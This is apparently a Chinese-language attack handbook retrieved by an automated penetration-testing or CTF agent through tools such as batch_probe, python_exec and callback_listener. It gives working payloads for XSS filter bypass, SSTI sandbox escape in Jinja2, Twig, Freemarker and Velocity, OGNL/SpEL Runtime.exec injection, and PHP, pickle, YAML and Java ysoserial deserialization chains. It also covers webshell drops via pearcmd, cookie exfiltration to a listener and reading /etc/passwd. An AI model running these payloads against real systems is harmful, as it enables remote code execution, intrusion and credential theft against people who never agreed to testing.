# XSS / SSTI / 反序列化专题兵器库（xss_ssti_deser）

本手册供 `search_docs` 按需检索，覆盖 XSS 过滤迭代、SSTI 沙箱逃逸与 Java/PHP/Python 反序列化。每节自成完整闭环，可直接指导工具参数与测试顺序。

## 服务端 XSS 迭代绕过与 batch_probe（XSS filter bypass batch_probe）
先用 `batch_probe(action="fuzz_payloads")` 一次并发提交 20~30 个变体并按「状态码/长度/特征」自动聚类：标签换型（`<script>`→`<img>`→`<svg>`→`<details open ontoggle>`→`<math>`→`<marquee>`）、事件换型（`onerror`→`onload`→`onanimationstart`→`ontoggle`）、变形（无引号、反斜杠、大小写混排、双重 URL 编码、HTML 实体、换行/制表符拆分 `<scr\tipt>`）。看聚类里哪组不触发过滤回显（Cross 31/32 类服务端常直接回显拦截提示或剥离结果）→ 针对存活上下文（属性逃逸/JS 字符串闭合/SVG 上下文）精调最终载荷。若目标是「外部 Admin Bot 访问链接」或「DOM XSS」才用 `callback_listener`/`browser_inspect` 收 Cookie，**服务端回显场景不要干等回调**。

## Jinja2 Twig SSTI 识别与沙箱逃逸（SSTI sandbox escape jinja2 twig）
引擎探针用 `batch_probe fuzz_payloads` 一次提交 `{{7*7}}`、`${7*7}`、`<%=7*7%>`、`#{7*7}`、`{{config}}`、`{{7*'7'}}`：回显 49/7777777 即定引擎（Jinja2/Twig/Freemarker/Pug/ERB）。Jinja2 沙箱绕过链：`{{''.__class__.__mro__[1].__subclasses__()}}` 找 `subprocess.Popen`/`os._wrap_close` → 下标实例化读命令回显；过滤点号/下划线时改用 `attr()`、`|attr('__class__')`、`request.args`/`request.values` 传参、`lipsum.__globals__`、`cycler.__init__.__globals__` 间接入链。命中后先读 `/etc/passwd` 或 `id` 验证再升级 RCE。

## Java OGNL SpEL 表达式注入（OGNL SpEL expression injection）
识别特征：参数报错含 `ognl.` / `NoSuchPropertyException` / `SpelEvaluationException` / 框架为 Struts2/Spring。OGNL 探针：`${7*7}`、`%{7*7}`、`#{7*7}`；受限环境绕过：`#context`、`#_memberAccess` 关闭安全限制、`@java.lang.Runtime@getRuntime().exec()`、静态方法替代（`@org.apache.commons.io.IOUtils@toString(...)`）、反射构造（`new javax.script.ScriptEngineManager().getEngineByName('js').eval(...)`）。SpEL 探针：`${T(java.lang.Runtime).getRuntime().exec('id')}`、`${''.getClass().forName('java.lang.Runtime')...}`。用 `batch_probe fuzz_payloads` 快速定位未禁用的表达式特征再手工收敛。

## PHP 反序列化 POP 链（PHP POP deserialization magic methods）
入口特征：Cookie/参数含 `O:数字:` 前缀序列化串或框架提示 `unserialize()`。魔术方法入口：`__wakeup`（CVE 绕过：改属性个数使 `__wakeup` 不执行）、`__destruct`/`__toString`/`__invoke` 链自动触发。构造：`python_exec` 生成精确长度 `O:ClassName:N:{...}` 串（私有/保护属性须 `\x00ClassName\x00prop` 并 URL 编码）；`phar://` 伪协议可在文件操作处触发反序列化。本地可用 `php` CLI 或反代测试验证 POP 链后再打目标。

## Python Pickle YAML 反序列化（pickle yaml deserialization green pickle）
识别特征：Base64 `gASV...`（pickle 魔数）、`yaml.load` 提示、Green pickle 类题型。先 `python_exec` 用 `pickletools.dis` 静态反汇编分析 opcode 白名单限制：`GLOBAL`/`REDUCE` 被禁时改用 `EXT`+`INST`+`BUILD`、嵌套属性查找（`getattr` 链）、`os.system` 经 `functools`/`subprocess` 间接调用构造 gadget；YAML 逃逸用 `!!python/object/apply:os.system` 或自定义 `__reduce__`。生成 payload 后本地同版本环境验证再提交。

## Twig Freemarker Velocity 沙箱逃逸与 PHP 补链（Twig Freemarker Velocity SSTI RCE sandbox ysoserial PHP upload）
触发指纹：报错栈含 `Twig`/`Freemarker`/`Velocity`/`ObjectWrapper`，或探针 `{{7*7}}=49`、`${7*7}`、`#set`/`$!` 命中引擎。优先工具：`batch_probe fuzz_payloads` 定引擎、`python_exec` 构造链、`browser_inspect` 验证。Payload：Twig 非沙箱 `{{['id']|filter('system')}}` / `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`，沙箱模式改 `{{["id"]|map("system")|join}}` 或 `{{attribute(object, '__class__')...}}`（Twig 3.1 需 `map` 变体）；Freemarker `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`，被拦则用 `ObjectConstructor` 反射 `ProcessBuilder`：`<#assign ob="freemarker.template.utility.ObjectConstructor"?new()><#assign pr=ob("java.lang.ProcessBuilder",["id"]).start()><#assign is=pr.getInputStream()>` 配 `#list` 逐字节读取；Velocity `#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))#set($chr=$x.class.forName('java.lang.Character'))#set($ex=$rt.getRuntime().exec('id'))$ex.waitFor()#set($out=$ex.getInputStream())#foreach($i in [1..$out.available()])$chr.toChars($out.read())#end`。PHP 无文件 LFI 补链：`session.upload_progress` 投毒包含 `/tmp/sess_<PHPSESSID>`、`/proc/self/fd/N` 枚举、或 `pearcmd.php` 经 `?+config-create+/...` 落地 webshell。成功：命令回显（如 `uid=`）或落地文件可达；沙箱/白名单报错记录被拦类名换载荷，3 变体无果记 `rule_out`。

## Java ysoserial 反序列化链与 URLDNS 探针（java ysoserial CC1 CC6 CB URLDNS deserialization）
识别特征：Cookie/参数/Base64 首 4 字节 `rO0A`（Java 序列化魔数 `0xACED0005`）、报错栈含 `ObjectInputStream`/`readObject`。环境约束：当前容器无 JRE 与 `/app/ysoserial.jar`，禁止调用 `java -jar`；需先用 `callback_listener start` 监听外带，再用 `python_exec` 手工构造 `URLDNS` 序列化字节包（标准 `HashMap` + `java.net.URL` 二进制序列化流，base64/URL 编码投递）后 `poll` 验证反序列化点。命令执行链按异常栈暴露的依赖库与类名选择：`CC6`（CommonsCollections 3.x，最稳）、`CC1`、`CC3`（TemplatesImpl）、`CC5`/`CC2`、`CB1`（CommonsBeanutils 1.9.x）、`Hibernate1`/`JSON1`，结合源码审计或目标报错栈定位可用 gadget 类后用 `python_exec` 拼装对应序列化字节流并编码投递（可配合 `bash -c {echo,<base64>}|{base64,-d}|bash` 规避空格过滤）。停损：URLDNS 无回连 = 非 `readObject` 入口，记 `rule_out`；单链连续 3 变体报 `ClassNotFoundException` 换下一类库依赖。
